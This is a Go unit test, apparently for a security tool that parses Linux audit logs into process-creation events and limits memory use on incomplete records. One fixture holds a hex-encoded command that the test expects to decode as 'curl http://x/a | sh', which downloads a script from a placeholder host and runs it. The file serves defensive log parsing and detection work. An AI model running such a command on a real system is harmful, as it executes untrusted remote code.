//go:build linux

package main

import (
	"strings"
	"testing"
)

func TestAudit(t *testing.T) {
	a := newAudit()
	var out []Line
	for _, l := range strings.Split(`type=SYSCALL msg=audit(1767117600.123:42): arch=c000003e syscall=59 success=yes exit=0 a0=55 a1=66 items=2 ppid=1 pid=9 auid=1000 uid=0 gid=0 tty=pts0 ses=3 comm="bash" exe="/usr/bin/bash" key="elucetic-programs"
type=EXECVE msg=audit(1767117600.123:42): argc=3 a0="bash" a1="-c" a2=6375726C20687474703A2F2F782F61207C207368
type=CWD msg=audit(1767117600.123:42): cwd="/tmp"
type=PATH msg=audit(1767117600.123:42): item=0 name="/usr/bin/bash"
type=PROCTITLE msg=audit(1767117600.123:42): proctitle=62617368
type=SYSCALL msg=audit(1767117601.000:43): success=no exe="/x"
type=EXECVE msg=audit(1767117601.000:43): argc=1 a0="x"
type=PROCTITLE msg=audit(1767117601.000:43): proctitle="x"
type=USER_LOGIN msg=audit(1767117601.000:44): x=1
rubbish`, "\n") {
		out = append(out, a.text(l)...)
	}
	if len(out) != 1 {
		t.Fatalf("%+v", out)
	}
	f := out[0].F
	if f["CommandLine"] != "bash -c curl http://x/a | sh" || f["Image"] != "/usr/bin/bash" || f["User"] != "root" || f["CurrentDirectory"] != "/tmp" || f["a1"] != "-c" || f["LogonId"] != "1000" || out[0].T.Year() != 2025 {
		t.Errorf("%+v", out[0])
	}
	for i := range 5000 { // records without an end don't fill the memory
		a.take("SYSCALL", string(rune(i))+"x", `exe="/x"`, out[0].T)
	}
	if len(a.open) > 501 {
		t.Error(len(a.open))
	}
}
